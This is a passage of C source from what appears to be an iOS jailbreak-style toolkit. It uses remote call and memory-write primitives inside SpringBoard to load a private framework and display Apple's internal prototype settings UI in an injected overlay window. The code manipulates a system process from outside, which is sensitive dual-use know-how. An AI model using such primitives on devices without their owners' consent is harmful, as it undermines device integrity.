        r_msg2_main(editingServer, "reloadDomains", 0, 0, 0, 0);
    uint64_t groups = r_responds(editingServer, "domainGroupNames")
        ? r_msg2_main(editingServer, "domainGroupNames", 0, 0, 0, 0) : 0;
    uint64_t module = r_responds(editingServer, "settingsEditingModule")
        ? r_msg2_main(editingServer, "settingsEditingModule", 0, 0, 0, 0)
        : 0;
    uint64_t sections = sbis_count_of(module, "numberOfSections");
    uint64_t enabled = sbis_count_of(module, "enabledSections");
    uint64_t rows0 = 0;
    if (r_is_objc_ptr(module) && sections > 0 &&
        r_responds(module, "sectionAtIndex:")) {
        uint64_t section0 = r_msg2_main(module, "sectionAtIndex:",
                                        0, 0, 0, 0);
        rows0 = sbis_count_of(section0, "numberOfRows");
    }
    printf("[SBINTERNAL] diag: foundation editingServer=0x%llx "
           "groups=%llu module=0x%llx sections=%llu "
           "enabledSections=%llu rowsInSection0=%llu\n",
           (unsigned long long)editingServer,
           (unsigned long long)sbis_count_of(groups, "count"),
           (unsigned long long)module, (unsigned long long)sections,
           (unsigned long long)enabled, (unsigned long long)rows0);
    if (outDomainServer) *outDomainServer = domainServer;
    if (outEditingServer) *outEditingServer = editingServer;
    if (!r_is_objc_ptr(module) || sections == 0 || rows0 == 0) return 0;
    return module;
}


// --- Daemon look (prototyped 24A446, sweep/audit-sb-internal-look.md) ---
// PTDefaults.multiWindowMode (registered default 0): 0=Fullscreen,
// 1=Windowed, 2=Multi-Window. Fullscreen: no window frame, settings VC
// is root. Windowed/Multi: PrototypeWindowController chrome (glass
// radius 30, content inset 14 radius 16, resize handle 80x80 orange
// arc) and the default-frame formula below. Move/resize pan handlers
// cannot be reproduced without injected code (a frozen NSInvocation
// takes no gesture argument); double-tap reset to the default frame
// can, and is. That difference is announced, not hidden.
typedef struct { double x, y, w, h; } SBISRect;

static void sbis_set_rect(uint64_t obj, const char *sel, SBISRect r)
{
    if (r_is_objc_ptr(obj) && r_responds(obj, sel))
        r_msg2_main_raw(obj, sel, &r, sizeof(r), NULL, 0, NULL, 0, NULL, 0);
}
static void sbis_set_double(uint64_t obj, const char *sel, double v)
{
    if (r_is_objc_ptr(obj) && r_responds(obj, sel))
        r_msg2_main_raw(obj, sel, &v, sizeof(v), NULL, 0, NULL, 0, NULL, 0);
}
static uint64_t sbis_color(const char *sel)
{
    uint64_t cls = r_class("UIColor");
    uint64_t c = r_is_objc_ptr(cls) ? r_msg2_main(cls, sel, 0, 0, 0, 0) : 0;
    return r_is_objc_ptr(c) ? c : 0;
}
static void sbis_corner(uint64_t view, double radius)
{
    uint64_t layer = r_is_objc_ptr(view) && r_responds(view, "layer")
        ? r_msg2_main(view, "layer", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(layer)) return;
    sbis_set_double(layer, "setCornerRadius:", radius);
    uint64_t curve = r_nsstr_retained("continuous"); // kCACornerCurveContinuous
    if (r_is_objc_ptr(curve)) {
        if (r_responds(layer, "setCornerCurve:"))
            r_msg2_main(layer, "setCornerCurve:", curve, 0, 0, 0);
        r_msg2(curve, "release", 0, 0, 0, 0);
    }
    if (r_responds(layer, "setMasksToBounds:"))
        r_msg2_main(layer, "setMasksToBounds:", 1, 0, 0, 0);
}
static long sbis_multi_window_mode(void)
{
    uint64_t cls = r_class("PTDefaults");
    uint64_t d = r_is_objc_ptr(cls)
        ? r_msg2_main(cls, "sharedInstance", 0, 0, 0, 0) : 0;
    long mode = -1;
    if (r_is_objc_ptr(d) && r_responds(d, "multiWindowMode"))
        mode = (long)(int64_t)r_msg2_main(d, "multiWindowMode", 0, 0, 0, 0);
    printf("[SBINTERNAL] diag: multiWindowMode=%ld (%s)\n", mode,
           mode == 1 ? "Windowed" : mode == 2 ? "Multi-Window" : "Fullscreen");
    return (mode == 1 || mode == 2) ? mode : 0;
}
static double sbis_clamp(double v, double lo, double hi)
{
    if (hi < lo) hi = lo;
    return v < lo ? lo : v > hi ? hi : v;
}
// PrototypeWindowMetrics.defaultFrame (disassembly): readable width is
// the pad readableContentGuide width, 0.9W on phone.
static SBISRect sbis_default_frame(SBISRect b, double readable, long index)
{
    double w = b.w - 32.0;
    if (w >= 268.0) {
        double want = readable + 28.0;
        if (want < 268.0) want = 268.0;
        if (w > want) w = want;
    }
    double h = b.h - 32.0;
    if (h >= 248.0) {
        double want = b.h * 0.45 + 28.0;
        if (want < 248.0) want = 248.0;
        if (h > want) h = want;
    }
    double off = 32.0 * (double)index;
    SBISRect r;
    r.x = sbis_clamp((b.w - w) * 0.5 + off, 16.0, b.x + b.w - w - 16.0);
    r.y = sbis_clamp(60.0 + off, 16.0, b.y + b.h - h - 16.0);
    r.w = w; r.h = h;
    return r;
}
static double sbis_readable_width(uint64_t windowScene, double screenW)
{
    uint64_t traits = r_is_objc_ptr(windowScene) &&
                      r_responds(windowScene, "traitCollection")
        ? r_msg2_main(windowScene, "traitCollection", 0, 0, 0, 0) : 0;
    long idiom = r_is_objc_ptr(traits) &&
                 r_responds(traits, "userInterfaceIdiom")
        ? (long)(int64_t)r_msg2_main(traits, "userInterfaceIdiom", 0, 0, 0, 0)
        : 0;
    if (idiom != 1) return screenW * 0.9; // phone
    uint64_t viewCls = r_class("UIView");
    uint64_t probe = r_is_objc_ptr(viewCls)
        ? r_msg2_main(viewCls, "alloc", 0, 0, 0, 0) : 0;
    SBISRect square = {0, 0, screenW, screenW};
    probe = r_is_objc_ptr(probe)
        ? r_msg2_main_raw(probe, "initWithFrame:", &square, sizeof(square),
                          NULL, 0, NULL, 0, NULL, 0) : 0;
    double readable = 0;
    if (r_is_objc_ptr(probe)) {
        if (r_responds(probe, "layoutIfNeeded"))
            r_msg2_main(probe, "layoutIfNeeded", 0, 0, 0, 0);
        uint64_t guide = r_responds(probe, "readableContentGuide")
            ? r_msg2_main(probe, "readableContentGuide", 0, 0, 0, 0) : 0;
        SBISRect lf = {0, 0, 0, 0};
        if (r_is_objc_ptr(guide))
            r_msg2_main_struct_ret(guide, "layoutFrame", &lf, sizeof(lf),
                                   NULL, 0, NULL, 0, NULL, 0, NULL, 0);
        readable = lf.w;
        r_msg2_main(probe, "release", 0, 0, 0, 0);
    }
    return readable > 0 ? readable : screenW * 0.9;
}
// Frozen [window setFrame:rect] for the double-tap reset.
static uint64_t sbis_frame_invocation(uint64_t window, SBISRect r)
{
    if (!r_is_objc_ptr(window) || !r_responds(window, "setFrame:")) return 0;
    uint64_t sel = r_sel("setFrame:");
    uint64_t sig = sel ? r_msg2_main(window, "methodSignatureForSelector:",
                                     sel, 0, 0, 0) : 0;
    uint64_t invCls = r_class("NSInvocation");
    uint64_t inv = r_is_objc_ptr(sig) && r_is_objc_ptr(invCls)
        ? r_msg2_main(invCls, "invocationWithMethodSignature:", sig, 0, 0, 0)
        : 0;
    if (!r_is_objc_ptr(inv)) return 0;
    uint64_t retained = r_msg2_main(inv, "retain", 0, 0, 0, 0);
    if (r_is_objc_ptr(retained)) inv = retained;
    r_msg2_main(inv, "setTarget:", window, 0, 0, 0);
    r_msg2_main(inv, "setSelector:", sel, 0, 0, 0);
    uint64_t buf = r_dlsym_call(R_TIMEOUT, "calloc", 1, sizeof(r), 0, 0, 0, 0, 0, 0);
    if (buf && remote_write(buf, &r, sizeof(r)))
        r_msg2_main(inv, "setArgument:atIndex:", buf, 2, 0, 0);
    if (buf) r_dlsym_call(R_TIMEOUT, "free", buf, 0, 0, 0, 0, 0, 0, 0);
    r_msg2_main(inv, "retainArguments", 0, 0, 0, 0);
    return inv;
}
static uint64_t sbis_make_view(SBISRect frame, uint64_t autoresizing)
{
    uint64_t cls = r_class("UIView");
    uint64_t v = r_is_objc_ptr(cls) ? r_msg2_main(cls, "alloc", 0, 0, 0, 0) : 0;
    v = r_is_objc_ptr(v)
        ? r_msg2_main_raw(v, "initWithFrame:", &frame, sizeof(frame),
                          NULL, 0, NULL, 0, NULL, 0) : 0;
    if (!r_is_objc_ptr(v)) return 0;
    uint64_t clear = sbis_color("clearColor");
    if (clear && r_responds(v, "setBackgroundColor:"))
        r_msg2_main(v, "setBackgroundColor:", clear, 0, 0, 0);
    if (r_responds(v, "setAutoresizingMask:"))
        r_msg2_main(v, "setAutoresizingMask:", autoresizing, 0, 0, 0);
    return v;
}
// Windowed chrome inside a plain container VC, daemon order and
// metrics. Returns the container VC (retained by caller via window),
// or 0. glassUsed reports whether UIGlassEffect was available.
static uint64_t sbis_make_chrome_container(uint64_t settingsVC, SBISRect frame,
                                           uint64_t window, bool *glassUsed)
{
    if (glassUsed) *glassUsed = false;
    uint64_t vcCls = r_class("UIViewController");
    uint64_t container = r_is_objc_ptr(vcCls)
        ? r_msg2_main(vcCls, "alloc", 0, 0, 0, 0) : 0;
    container = r_is_objc_ptr(container)
        ? r_msg2_main(container, "init", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(container)) return 0;
    uint64_t root = r_responds(container, "view")
        ? r_msg2_main(container, "view", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(root)) return 0;
    uint64_t clear = sbis_color("clearColor");
    if (clear && r_responds(root, "setBackgroundColor:"))
        r_msg2_main(root, "setBackgroundColor:", clear, 0, 0, 0);
    SBISRect bounds = {0, 0, frame.w, frame.h};
    SBISRect content = {14, 14, frame.w - 28, frame.h - 28};
    const uint64_t flexWH = 2 | 16; // FlexibleWidth|FlexibleHeight
    // Glass (UIGlassEffect style 0), radius 30.
    uint64_t glass = 0;
    uint64_t glassCls = r_class("UIGlassEffect");
    uint64_t effect = r_is_objc_ptr(glassCls) &&
                      r_responds(glassCls, "effectWithStyle:")
        ? r_msg2_main(glassCls, "effectWithStyle:", 0, 0, 0, 0) : 0;
    uint64_t veCls = r_class("UIVisualEffectView");
    if (r_is_objc_ptr(effect) && r_is_objc_ptr(veCls)) {
        glass = r_msg2_main(veCls, "alloc", 0, 0, 0, 0);
        glass = r_is_objc_ptr(glass)
            ? r_msg2_main(glass, "initWithEffect:", effect, 0, 0, 0) : 0;
        if (glassUsed) *glassUsed = r_is_objc_ptr(glass);
    }
    if (!r_is_objc_ptr(glass)) glass = sbis_make_view(bounds, flexWH);
    if (r_is_objc_ptr(glass)) {
        sbis_set_rect(glass, "setFrame:", bounds);
        if (r_responds(glass, "setAutoresizingMask:"))
            r_msg2_main(glass, "setAutoresizingMask:", flexWH, 0, 0, 0);
        sbis_corner(glass, 30.0);
        r_msg2_main(root, "addSubview:", glass, 0, 0, 0);
        r_msg2_main(glass, "release", 0, 0, 0, 0);
    }
    // Chrome interaction band + double-tap reset (move pan: see above).
    uint64_t band = sbis_make_view(bounds, flexWH);
    if (r_is_objc_ptr(band)) {
        r_msg2_main(root, "addSubview:", band, 0, 0, 0);
        uint64_t tapCls = r_class("UITapGestureRecognizer");
        uint64_t resetInv = sbis_frame_invocation(window, frame);
        uint64_t tap = r_is_objc_ptr(tapCls) && r_is_objc_ptr(resetInv)
            ? r_msg2_main(tapCls, "alloc", 0, 0, 0, 0) : 0;
        tap = r_is_objc_ptr(tap) && r_responds(tap, "initWithTarget:action:")
            ? r_msg2_main(tap, "initWithTarget:action:",
                          resetInv, r_sel("invoke"), 0, 0) : 0;
        if (r_is_objc_ptr(tap)) {
            if (r_responds(tap, "setNumberOfTapsRequired:"))
                r_msg2_main(tap, "setNumberOfTapsRequired:", 2, 0, 0, 0);
            if (r_responds(band, "addGestureRecognizer:"))
                r_msg2_main(band, "addGestureRecognizer:", tap, 0, 0, 0);
            r_msg2_main(tap, "release", 0, 0, 0, 0);
        }
        r_msg2_main(band, "release", 0, 0, 0, 0);
    }
    // Resize handle: 80x80 bottom-right, orange arc r23 width 3.5.
    SBISRect handleFrame = {frame.w - 80, frame.h - 80, 80, 80};
    uint64_t handle = sbis_make_view(handleFrame, 1 | 8); // flex L/T margin
    if (r_is_objc_ptr(handle)) {
        uint64_t shapeCls = r_class("CAShapeLayer");
        uint64_t shape = r_is_objc_ptr(shapeCls)
            ? r_msg2_main(shapeCls, "alloc", 0, 0, 0, 0) : 0;
        shape = r_is_objc_ptr(shape)
            ? r_msg2_main(shape, "init", 0, 0, 0, 0) : 0;
        if (r_is_objc_ptr(shape)) {
            SBISRect hb = {0, 0, 80, 80};
            sbis_set_rect(shape, "setFrame:", hb);
            uint64_t clearC = sbis_color("clearColor");
            uint64_t orange = sbis_color("systemOrangeColor");
            uint64_t clearCG = r_is_objc_ptr(clearC) &&
                               r_responds(clearC, "CGColor")
                ? r_msg2_main(clearC, "CGColor", 0, 0, 0, 0) : 0;
            uint64_t orangeCG = r_is_objc_ptr(orange) &&
                                r_responds(orange, "CGColor")
                ? r_msg2_main(orange, "CGColor", 0, 0, 0, 0) : 0;
            if (clearCG && r_responds(shape, "setFillColor:"))
                r_msg2_main(shape, "setFillColor:", clearCG, 0, 0, 0);
            if (orangeCG && r_responds(shape, "setStrokeColor:"))
                r_msg2_main(shape, "setStrokeColor:", orangeCG, 0, 0, 0);
            sbis_set_double(shape, "setLineWidth:", 3.5);
            uint64_t cap = r_nsstr_retained("round"); // kCALineCapRound
            if (r_is_objc_ptr(cap)) {
                if (r_responds(shape, "setLineCap:"))
                    r_msg2_main(shape, "setLineCap:", cap, 0, 0, 0);
                r_msg2(cap, "release", 0, 0, 0, 0);
            }
            // bezierPathWithArcCenter:radius:startAngle:endAngle:
            // clockwise: has 5 arguments; build it with an invocation
            // so clockwise=1 (daemon) is really passed.
            uint64_t path = 0;
            {
                uint64_t pathCls = r_class("UIBezierPath");
                const char *arcSel =
                    "bezierPathWithArcCenter:radius:startAngle:endAngle:clockwise:";
                uint64_t sel = r_sel(arcSel);
                uint64_t sig = r_is_objc_ptr(pathCls) && sel
                    ? r_msg2_main(pathCls, "methodSignatureForSelector:",
                                  sel, 0, 0, 0) : 0;
                uint64_t invCls = r_class("NSInvocation");
                uint64_t inv = r_is_objc_ptr(sig) && r_is_objc_ptr(invCls)
                    ? r_msg2_main(invCls, "invocationWithMethodSignature:",
                                  sig, 0, 0, 0) : 0;
                if (r_is_objc_ptr(inv)) {
                    r_msg2_main(inv, "setTarget:", pathCls, 0, 0, 0);
                    r_msg2_main(inv, "setSelector:", sel, 0, 0, 0);
                    double center[2] = {50, 50}, radius = 23, start = 0,
                           end = 1.5707963267948966;
                    unsigned char clockwise = 1;
                    const void *args[5] = {center, &radius, &start, &end,
                                           &clockwise};
                    size_t sizes[5] = {sizeof(center), 8, 8, 8, 1};
                    for (int i = 0; i < 5; i++) {
                        uint64_t buf = r_dlsym_call(R_TIMEOUT, "calloc", 1,
                            sizes[i], 0, 0, 0, 0, 0, 0);
                        if (buf && remote_write(buf, args[i], sizes[i]))
                            r_msg2_main(inv, "setArgument:atIndex:",
                                        buf, (uint64_t)(i + 2), 0, 0);
                        if (buf)
                            r_dlsym_call(R_TIMEOUT, "free", buf, 0, 0, 0, 0, 0, 0, 0);
                    }
                    r_msg2_main(inv, "invoke", 0, 0, 0, 0);
                    uint64_t retBuf = r_dlsym_call(R_TIMEOUT, "calloc", 1, 8,
                                                   0, 0, 0, 0, 0, 0);
                    if (retBuf) {
                        r_msg2_main(inv, "getReturnValue:", retBuf, 0, 0, 0);
                        path = remote_read64(retBuf);
                        r_dlsym_call(R_TIMEOUT, "free", retBuf, 0, 0, 0, 0, 0, 0, 0);
                    }
                    if (!r_is_objc_ptr(path)) path = 0;
                }
            }
            uint64_t cgPath = r_is_objc_ptr(path) &&
                              r_responds(path, "CGPath")
                ? r_msg2_main(path, "CGPath", 0, 0, 0, 0) : 0;
            if (cgPath && r_responds(shape, "setPath:"))
                r_msg2_main(shape, "setPath:", cgPath, 0, 0, 0);
            printf("[SBINTERNAL] diag: resize arc path=0x%llx cgPath=0x%llx\n",
                   (unsigned long long)path, (unsigned long long)cgPath);
            uint64_t layer = r_responds(handle, "layer")
                ? r_msg2_main(handle, "layer", 0, 0, 0, 0) : 0;
            if (r_is_objc_ptr(layer) && r_responds(layer, "addSublayer:"))
                r_msg2_main(layer, "addSublayer:", shape, 0, 0, 0);
            r_msg2_main(shape, "release", 0, 0, 0, 0);
        }
        r_msg2_main(root, "addSubview:", handle, 0, 0, 0);
        r_msg2_main(handle, "release", 0, 0, 0, 0);
    }
    // Content child, inset 14, radius 16 (daemon order: last, on top).
    if (r_responds(container, "addChildViewController:"))
        r_msg2_main(container, "addChildViewController:", settingsVC, 0, 0, 0);
    uint64_t contentView = r_responds(settingsVC, "view")
        ? r_msg2_main(settingsVC, "view", 0, 0, 0, 0) : 0;
    if (r_is_objc_ptr(contentView)) {
        sbis_set_rect(contentView, "setFrame:", content);
        if (r_responds(contentView, "setAutoresizingMask:"))
            r_msg2_main(contentView, "setAutoresizingMask:", flexWH, 0, 0, 0);
        sbis_corner(contentView, 16.0);
        r_msg2_main(root, "addSubview:", contentView, 0, 0, 0);
    }
    if (r_responds(settingsVC, "didMoveToParentViewController:"))
        r_msg2_main(settingsVC, "didMoveToParentViewController:",
                    container, 0, 0, 0);
    return container;
}

bool sb_internal_settings_show_in_session(const char *domainClassName)
{
    uint64_t app = sbis_app();
    if (!app) {
        log_user("[SBINTERNAL] UIApplication missing; nothing changed.\n");
        return false;
    }
    sb_internal_settings_hide_in_session();

    // Resolve the root settings object.
    uint64_t rootSettings = 0;
    const char *source = "SBPrototypeController.rootSettings";
    if (domainClassName && domainClassName[0]) {
        uint64_t domainCls = r_class(domainClassName);
        if (r_is_objc_ptr(domainCls) && r_responds(domainCls, "rootSettings")) {
            rootSettings = r_msg2_main(domainCls, "rootSettings", 0, 0, 0, 0);
            source = domainClassName;
        }
        if (!r_is_objc_ptr(rootSettings)) {
            printf("[SBINTERNAL] diag: domain %s rootSettings missing, "
                   "falling back to SBPrototypeController\n", domainClassName);
            rootSettings = 0;
        }
    }
    uint64_t prototypeController = 0;
    if (!r_is_objc_ptr(rootSettings)) {
        uint64_t controllerCls = r_class("SBPrototypeController");
        uint64_t controller = r_is_objc_ptr(controllerCls)
            ? r_msg(controllerCls, r_sel("sharedInstance"), 0, 0, 0, 0) : 0;
        if (!r_is_objc_ptr(controller) && r_is_objc_ptr(controllerCls)) {
            controller = r_msg2_main(controllerCls, "sharedInstance", 0, 0, 0, 0);
        }
        if (r_is_objc_ptr(controller) && r_responds(controller, "rootSettings")) {
            rootSettings = r_msg2_main(controller, "rootSettings", 0, 0, 0, 0);
        }
        prototypeController = controller;
        printf("[SBINTERNAL] diag: SBPrototypeController=0x%llx rootSettings=0x%llx\n",
               (unsigned long long)controller, (unsigned long long)rootSettings);
    }
    if (!r_is_objc_ptr(rootSettings)) {
        log_user("[SBINTERNAL] No root settings object found; nothing changed.\n");
        return false;
    }
    if (sbis_try_proper_route(prototypeController)) return true;
    // User-authorized substitute (2026-12-30): the proper route was
    // tried first and the prototyped daemon did not connect
    // (pid=0, isInternalInstall=0 in this environment), so show the
    // real PTUISettingsController in-process in our own overlay
    // window. This is announced in the log and on screen; it is not
    // a silent degradation. XPC is only needed for the daemon scene
    // hosting; the settings table itself (PTUISettingsController /
    // PTUIModuleController over PTSettings) is in-process UI linked
    // into SpringBoard.
    log_user("[SBINTERNAL] Proper route unavailable (prototyped daemon "
             "absent); showing substitute in-process overlay "
             "(user-authorized).\n");

    // PTUISettingsController (PrototypeToolsUI, linked into SpringBoard).
    uint64_t settingsCls = r_class("PTUISettingsController");
    if (!r_is_objc_ptr(settingsCls)) {
        // Try loading the framework explicitly, then look again.
        uint64_t path = r_alloc_str(
            "/System/Library/PrivateFrameworks/PrototypeToolsUI.framework/PrototypeToolsUI");
        if (path) {
            r_dlsym_call(R_TIMEOUT, "dlopen", path, 2, 0, 0, 0, 0, 0, 0);
            r_free(path);
        }
        settingsCls = r_class("PTUISettingsController");
    }
    if (!r_is_objc_ptr(settingsCls) ||
        !r_responds(settingsCls, "alloc")) {
        log_user("[SBINTERNAL] PTUISettingsController missing; nothing changed.\n");
        return false;
    }

    // Daemon look: mode + cache (AppDelegate cachedSingleWindowRoot-
    // ViewController / cachedWindowedNormalizedFrame). Fullscreen and
    // Windowed reuse the settings VC; Multi-Window always builds a
    // fresh one and drops the cache. A domain-specific open never
    // reuses (the daemon root module is always the same; ours is not).
    long windowMode = sbis_multi_window_mode();
    uint64_t cache = sbis_assoc_get(app, "cyanideSBInternalCache");
    if (!cache) {
        uint64_t dictCls0 = r_class("NSMutableDictionary");
        cache = r_is_objc_ptr(dictCls0)
            ? r_msg2_main(dictCls0, "dictionary", 0, 0, 0, 0) : 0;
        if (r_is_objc_ptr(cache)) {
            uint64_t retained = r_msg2_main(cache, "retain", 0, 0, 0, 0);
            if (r_is_objc_ptr(retained)) cache = retained;
            sbis_assoc_set(app, "cyanideSBInternalCache", cache);
            r_msg2_main(cache, "release", 0, 0, 0, 0);
            cache = sbis_assoc_get(app, "cyanideSBInternalCache");
        }
    }
    uint64_t settingsVC = 0;
    uint64_t foundationDomainServer = 0, foundationEditingServer = 0;
    uint64_t foundationModule = 0;
    bool cacheHit = false;
    SBISRect cachedNorm = {0, 0, 0, 0};
    bool haveCachedNorm = false;
    if (cache && windowMode == 2) {
        sbis_dict_set(cache, "settingsVC", 0);
        sbis_dict_set(cache, "domainServer", 0);
        sbis_dict_set(cache, "editingServer", 0);
    } else if (cache && !(domainClassName && domainClassName[0])) {
        uint64_t cachedVC = sbis_dict_get(cache, "settingsVC");
        if (r_is_objc_ptr(cachedVC)) {
            settingsVC = r_msg2_main(cachedVC, "retain", 0, 0, 0, 0);
            if (!r_is_objc_ptr(settingsVC)) settingsVC = cachedVC;
            foundationDomainServer = sbis_dict_get(cache, "domainServer");
            foundationEditingServer = sbis_dict_get(cache, "editingServer");
            cacheHit = true;
            printf("[SBINTERNAL] diag: reusing cached settings VC "
                   "(daemon cache behaviour)\n");
        }
        const char *normKeys[4] = {"normX", "normY", "normW", "normH"};
        double normVals[4] = {0, 0, 0, 0};
        bool normOk = true;
        for (int i = 0; i < 4; i++) {
            uint64_t num = sbis_dict_get(cache, normKeys[i]);
            if (!r_is_objc_ptr(num) || !r_responds(num, "doubleValue")) {
                normOk = false; break;
            }
            r_msg2_main_struct_ret(num, "doubleValue", &normVals[i],
                                   sizeof(double), NULL, 0, NULL, 0,
                                   NULL, 0, NULL, 0);
        }
        if (normOk && normVals[2] > 0 && normVals[3] > 0) {
            cachedNorm.x = normVals[0]; cachedNorm.y = normVals[1];
            cachedNorm.w = normVals[2]; cachedNorm.h = normVals[3];
            haveCachedNorm = true;
        }
    }
    // Module diagnostics: PTUIModuleController is built from
    // [rootSettings module] (initWithSettings: -> _initWithModule:,
    // confirmed in the 24A446 PrototypeToolsUI binary). If that module
    // has no enabled sections the table is legitimately empty and the
    // overlay is black with only the dismiss check.
    uint64_t module = r_responds(rootSettings, "module")
        ? r_msg2_main(rootSettings, "module", 0, 0, 0, 0) : 0;
    uint64_t moduleSections = sbis_count_of(module, "numberOfSections");
    uint64_t moduleEnabled = sbis_count_of(module, "enabledSections");
    uint64_t moduleAll = sbis_count_of(module, "allSections");
    uint64_t moduleRows0 = 0;
    if (r_is_objc_ptr(module) && moduleSections > 0 &&
        r_responds(module, "sectionAtIndex:")) {
        uint64_t section0 = r_msg2_main(module, "sectionAtIndex:", 0, 0, 0, 0);
        moduleRows0 = sbis_count_of(section0, "numberOfRows");
    }
    {
        char rootClass[128], moduleClass[128];
        sbis_class_name(rootSettings, rootClass, sizeof(rootClass));
        sbis_class_name(module, moduleClass, sizeof(moduleClass));
        uint64_t suppress = r_responds(rootSettings,
            "suppressesIntrospectionOnCustomerInstalls")
            ? r_msg2_main(rootSettings,
                          "suppressesIntrospectionOnCustomerInstalls",
                          0, 0, 0, 0) : 0;
        printf("[SBINTERNAL] diag: rootSettingsClass=%s module=%s "
               "sections=%llu enabledSections=%llu allSections=%llu "
               "rowsInSection0=%llu suppressesIntrospection=%llu\n",
               rootClass, moduleClass,
               (unsigned long long)moduleSections,
               (unsigned long long)moduleEnabled,
               (unsigned long long)moduleAll,
               (unsigned long long)moduleRows0,
               (unsigned long long)suppress);
    }
    if (!cacheHit) {
    settingsVC = r_msg2_main(settingsCls, "alloc", 0, 0, 0, 0);
    // Daemon-equivalent foundation first (PTDomainServer +
    // PTUIEditingServer -> settingsEditingModule, the daemon's own
    // construction). Only if that module is empty do we fall back to
    // the root settings object's module / key-built module, and that
    // fallback is announced, never silent.
    foundationModule = r_is_objc_ptr(settingsVC)
        ? sbis_build_daemon_module(domainClassName,
                                   &foundationDomainServer,
                                   &foundationEditingServer)
        : 0;
    if (r_is_objc_ptr(settingsVC) && r_is_objc_ptr(foundationModule) &&
        r_responds(settingsVC, "initWithRootModule:")) {
        printf("[SBINTERNAL] diag: presenting daemon-equivalent "
               "settingsEditingModule via initWithRootModule:\n");
        settingsVC = r_msg2_main(settingsVC, "initWithRootModule:",
                                 foundationModule, 0, 0, 0);
    } else if (r_is_objc_ptr(settingsVC) &&
        (moduleSections == 0 || moduleRows0 == 0)) {
        printf("[SBINTERNAL] diag: daemon-equivalent module empty; "
               "falling back to root settings module (announced, "
               "not equivalent)\n");
        // The settings object's own module has no rows (measured:
        // white/black overlay, dismiss check only). Build the module
        // foundation ourselves from the settings key structure and
        // present that; announced in the log, same settings object.
        printf("[SBINTERNAL] diag: module has no rows; building module "
               "from settings keys\n");
        uint64_t built = sbis_build_module(rootSettings);
        uint64_t builtSections = sbis_count_of(built, "numberOfSections");
        if (r_is_objc_ptr(built) && builtSections > 0 &&
            r_responds(settingsVC, "initWithRootModule:")) {
            settingsVC = r_msg2_main(settingsVC, "initWithRootModule:",
                                     built, 0, 0, 0);
        } else {
            printf("[SBINTERNAL] diag: built module unusable "
                   "(sections=%llu); using initWithRootSettings:\n",
                   (unsigned long long)builtSections);
            settingsVC = r_msg2_main(settingsVC, "initWithRootSettings:",
                                     rootSettings, 0, 0, 0);
        }
    } else {
        settingsVC = r_is_objc_ptr(settingsVC)
            ? r_msg2_main(settingsVC, "initWithRootSettings:",
                          rootSettings, 0, 0, 0) : 0;
    }
    } // !cacheHit
    if (!r_is_objc_ptr(settingsVC)) {
        log_user("[SBINTERNAL] PTUISettingsController init failed; nothing changed.\n");
        return false;
    }
    printf("[SBINTERNAL] diag: PTUISettingsController=0x%llx source=%s\n",
           (unsigned long long)settingsVC, source);

    // Presentation, daemon-shaped (audit-sb-internal-look.md):
    // Fullscreen = no frame, settings VC is root. Windowed/Multi =
    // default/normalized frame + chrome container. No background,
    // nav-bar, table frame/alpha forcing: the daemon touches none of
    // it, and forcing it is what made the substitute look wrong.
    // Substitute differences that remain, announced: our window at
    // level 2000 instead of the daemon scene (hostLevel+265), the
    // bottom banner, and no move/resize pan handler.
    uint64_t screenCls = r_class("UIScreen");
    uint64_t screen = r_is_objc_ptr(screenCls)
        ? r_msg2_main(screenCls, "mainScreen", 0, 0, 0, 0) : 0;
    SBISRect bounds = {0, 0, 390, 844};
    if (r_is_objc_ptr(screen)) {
        r_msg2_main_struct_ret(screen, "bounds", &bounds, sizeof(bounds),
                               NULL, 0, NULL, 0, NULL, 0, NULL, 0);
    }
    uint64_t keyWindow = r_msg2_main(app, "keyWindow", 0, 0, 0, 0);
    uint64_t windowScene = r_is_objc_ptr(keyWindow) &&
                           r_responds(keyWindow, "windowScene")
        ? r_msg2_main(keyWindow, "windowScene", 0, 0, 0, 0) : 0;
    SBISRect frame = bounds;
    if (windowMode != 0) {
        if (windowMode == 1 && haveCachedNorm) {
            frame.x = cachedNorm.x * bounds.w;
            frame.y = cachedNorm.y * bounds.h;
            frame.w = cachedNorm.w * bounds.w;
            frame.h = cachedNorm.h * bounds.h;
        } else {
            frame = sbis_default_frame(
                bounds, sbis_readable_width(windowScene, bounds.w), 0);
        }
    }
    uint64_t windowCls = r_class("UIWindow");
    uint64_t window = r_is_objc_ptr(windowCls)
        ? r_msg2_main(windowCls, "alloc", 0, 0, 0, 0) : 0;
    if (r_is_objc_ptr(window) && r_is_objc_ptr(windowScene) &&
        r_responds(window, "initWithWindowScene:")) {
        window = r_msg2_main(window, "initWithWindowScene:",
                             windowScene, 0, 0, 0);
    } else if (r_is_objc_ptr(window)) {
        window = r_msg2_main_raw(window, "initWithFrame:", &frame,
                                 sizeof(frame),
                                 NULL, 0, NULL, 0, NULL, 0);
    }
    printf("[SBINTERNAL] diag: window=0x%llx windowScene=0x%llx mode=%ld "
           "frame=%.0f,%.0f %.0fx%.0f bounds=%.0fx%.0f\n",
           (unsigned long long)window, (unsigned long long)windowScene,
           windowMode, frame.x, frame.y, frame.w, frame.h,
           bounds.w, bounds.h);
    if (!r_is_objc_ptr(window)) {
        r_msg2_main(settingsVC, "release", 0, 0, 0, 0);
        log_user("[SBINTERNAL] Could not create overlay window; nothing changed.\n");
        return false;
    }
    if (windowMode != 0) sbis_set_rect(window, "setFrame:", frame);
    double level = 2000.0; // substitute difference (daemon: scene +265)
    sbis_set_double(window, "setWindowLevel:", level);

    // Dismiss: daemon installs a Done bar button (systemItem 0) whose
    // action destroys the scene. Substitute: Done targeting the
    // frozen hide invocation. The orange Close button is only a
    // fallback if Done cannot be installed/read back.
    bool dismissInstalled = false;
    {
        uint64_t hideInv = sbis_noarg_invocation(window, "orderOut:");
        uint64_t itemCls = r_class("UIBarButtonItem");
        uint64_t item = r_is_objc_ptr(itemCls) && r_is_objc_ptr(hideInv)
            ? r_msg2_main(itemCls, "alloc", 0, 0, 0, 0) : 0;
        item = r_is_objc_ptr(item) &&
               r_responds(item, "initWithBarButtonSystemItem:target:action:")
            ? r_msg2_main(item, "initWithBarButtonSystemItem:target:action:",
                          0 /* Done */, hideInv, r_sel("invoke"), 0) : 0;
        if (r_is_objc_ptr(item) && r_responds(settingsVC, "setDismissButton:")) {
            r_msg2_main(settingsVC, "setDismissButton:", item, 0, 0, 0);
            uint64_t readback = r_responds(settingsVC, "dismissButton")
